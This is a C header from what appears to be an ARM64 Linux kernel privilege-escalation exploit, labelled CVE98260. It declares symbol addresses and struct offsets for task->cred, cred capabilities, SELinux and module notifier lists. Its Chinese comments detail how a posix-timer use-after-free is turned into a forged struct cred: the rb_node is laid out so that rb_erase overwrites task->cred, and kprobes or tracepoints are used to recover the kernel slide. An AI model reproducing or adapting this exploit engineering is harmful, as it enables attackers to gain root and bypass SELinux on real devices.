#ifndef KERNEL_OFFSETS_H
#define KERNEL_OFFSETS_H

#include <stdbool.h>
#include <stdint.h>

/*
 * ---- 方法开关：KO_TIMER_ALLOC_PROBE_OFF ----
 *
 * 该变量语义：
 *
 * == 0 ：不启用 kprobe 法，slide 走 kmem_cache_alloc tracepoint 的 call_site
 *        （calibrate-a 的 timer_link = do_timer_create+0xa8 法）。
 *
 * != 0 ：启用 kprobe 法，该值同时作为 do_timer_create 里的插桩指令偏移——
 *        slide     ：kprobe __arm64_sys_getpid 读 %pc，slide = ip - KO_LINK_GETPID
 *        timer 指针：kprobe do_timer_create+<该值> 读 %x19（alloc_posix_timer 被内联）
 *
 * 两条路径的代码都编译进二进制（源码里不用 #ifdef 裁剪），只由该值决定走哪条。
 * 默认 0 沿用 tracepoint 法；要 kprobe 法就填对应内核的偏移，nezha 6.12 为 0xb0
 * （默认值改 kernel_offsets.c，或直接用 --config 的 JSON 覆盖）。
 */

/*
 * ---- 伪造 cred 的摆放方式：一律分开摆 ----
 *
 * cred 放在 k_itimer 的 timerqueue_node 之后 CVE98260_CRED_NODE_DELTA 处，
 * 两者不重叠。
 *
 * 5.15 / 6.1 的 struct cred 中 usage 只有 4 字节（uid@4）：cred 压在 node 上时
 * node->__rb_parent_color 的高 32 位会被 memset 成 0，
 * 得到 0x00000000<low32(node_kva)>（未映射的用户地址）；rb_erase() 取 parent
 * 时解这个地址 -> Oops -> panic_on_oops，表现为页回收完成后立刻死机。
 * 而且 overlap 布局下 timerqueue_del() 的 rb_next() 会原样返回 node，
 * cleanup_timers 的 while (head->leftmost) 永远不退出（hard lockup），
 * 所以所有版本都走分开摆。
 *
 * node 被写成自洽的 rb_node：
 *   node[0x00] = cred 地址（可解，且 != node，能过 RB_EMPTY_NODE 检查）
 *   node[0x08] = NULL
 *   node[0x10] = &task->cred（rb_erase 的 tmp->__rb_parent_color = pc 把 cred
 *                地址写进 task->cred，随后 __rb_change_child 踩掉 cred+8 的
 *                gid/suid，由 one_uaf(g_cred_kva + 8) 零写修回）
 * 并且 cred 自己也要能当 rb_node 收尾（waitpid 回收最后一个线程时
 * __exit_signal -> posix_cpu_timers_exit_group 的 while(rb_leftmost) 循环
 * 只有 rb_next() 返回 NULL 才会停）：
 *   cred[0x00] = usage <= 3   -> rb_parent(cred) == NULL
 *   cred[0x08] = node 地址    -> rb_next(node) 能沿 parent 爬到 cred 再返回 NULL
 * 缺任何一条，rb_leftmost 都会变成野指针，下一轮把 cred 当 rb_node 用并
 * 把 pc 写进 &task->cred（= 2），当场 panic。
 */
/* cred 相对 node 的偏移（字节）。必须 8 字节对齐；下限不许压到
 * k_itimer 本体上（运行期校验 KITIMER_NODE + DELTA >= KITIMER_SIZE，6.6 为
 * 0x108-0x78=0x90，5.15 更宽），同时留出内核写 node+0x48（it.cpu.firing /
 * firing_list / 时间戳）的空间。 */
#define CVE98260_CRED_NODE_DELTA   0x100

#if (CVE98260_CRED_NODE_DELTA > 0x1000) || (CVE98260_CRED_NODE_DELTA & 7)
#error "CVE98260_CRED_NODE_DELTA must be 8-byte aligned and <= 0x1000"
#endif


/* ---- 链接地址（link-time kernel addresses） ---- */
extern uint64_t KO_TIMER_LINK;
extern uint64_t KO_CRED_LINK;
extern uint64_t KO_SELINUX_LINK;
extern uint64_t KO_USER_NS;
extern uint64_t KO_ROOT_USER;
extern uint64_t KO_GROUPS;
extern uint64_t KO_UCOUNTS;
extern uint64_t KO_TASK_ALLOC_LINK;
extern uint64_t KO_TRACE_SYS_EXIT_LINK;
extern uint32_t KO_TRACEPOINT_FUNCS_OFF;
extern uint64_t KO_LOAD_MODULE_LINK;
extern uint64_t KO_KPROBE_TABLE_LINK;
/* struct kprobe 字段偏移（load_module 门禁），缺省 0x28/0x10/0x40 */
extern uint32_t KO_KPROBE_ADDR_OFF;
extern uint32_t KO_KPROBE_LIST_OFF;
extern uint32_t KO_KPROBE_PRE_OFF;
/* module_notify_list 截断用的锚点与结构体偏移 */
extern uint64_t KO_MODULE_NOTIFY_LIST_LINK;
extern uint64_t KO_TRACE_MODULE_NOTIFY_LINK;
extern uint32_t KO_NOTIFY_HEAD_OFF;
extern uint32_t KO_NOTIFIER_NEXT_OFF;

/* ---- task_struct / k_itimer 偏移 ---- */
extern uint32_t KO_TASK_CRED;
extern uint32_t KO_TASK_STRUCT_SIZE;
extern uint32_t KO_CRED_UID;
extern uint32_t KO_KITIMER_NODE;
extern uint64_t KO_KITIMER_SIZE;

/*
 * ---- skb_shared_info 尺寸 ----
 * SKB_DATA_ALIGN(sizeof(struct skb_shared_info))，即 uaf_plant 里的
 * KO_SKB_SHINFO。它决定 __alloc_skb 里
 *     skb->end = ksize(head) - KO_SKB_SHINFO
 * 也就是 8KB skb head 真正能被 write() 填满的线性区上限
 * （本机 0x180 -> 8192 - 384 = 7808；旧代码写死的 7872 等于 0x140）。
 * 由 profile builder 从 BTF 取 sizeof，再按 SMP_CACHE_BYTES=64 上对齐。
 */
extern uint32_t KO_SKB_SHINFO;

/* ---- struct cred 布局 ---- */
extern uint32_t KO_CRED_SIZE;
extern uint32_t KO_CRED_CAP_INH;
extern uint32_t KO_CRED_CAP_PERM;
extern uint32_t KO_CRED_CAP_EFF;
extern uint32_t KO_CRED_CAP_BSET;
extern uint32_t KO_CRED_CAP_AMB;
extern uint32_t KO_CRED_OFF_SECURITY;
extern uint32_t KO_CRED_OFF_USER;
extern uint32_t KO_CRED_OFF_USER_NS;
extern uint32_t KO_CRED_OFF_UCOUNTS;
extern uint32_t KO_CRED_OFF_GROUPS;


/* ---- kprobe 插桩目标符号名（文本项，不从 JSON 读） ---- */
#define KO_GETPID_PROBE       "__arm64_sys_getpid"
#define KO_TIMER_ALLOC_PROBE_NAME  "do_timer_create+0x"
/* 0 = 不启用 kprobe 法；非 0 = do_timer_create 的插桩偏移（nezha 6.12 = 0xb0） */
extern uint32_t KO_TIMER_ALLOC_PROBE_OFF;

/* ---- fetch 串（读寄存器） ---- */
#define KO_GETPID_FETCH       "ip=%pc:x64"
#define KO_TIMER_ALLOC_FETCH_PREFIX  "timer=%x"
extern uint64_t KO_TIMER_ALLOC_FETCH_REG;   /* 默认 0，读寄存器 x0 */
#define KO_TIMER_ALLOC_FETCH_SUFFIX  ":x64"

/* ---- 链接地址 ---- */
extern uint64_t KO_LINK_GETPID;  /* 默认 0xffffffc0801022a8 = __arm64_sys_getpid */

/*
 * ---- 运行期加载接口（kernel_offsets.c） ----
 */

bool kernel_offsets_load_from_json(const char *json_text);

bool kernel_offsets_load_from_sh(const char *sh_path);

#endif /* KERNEL_OFFSETS_H */
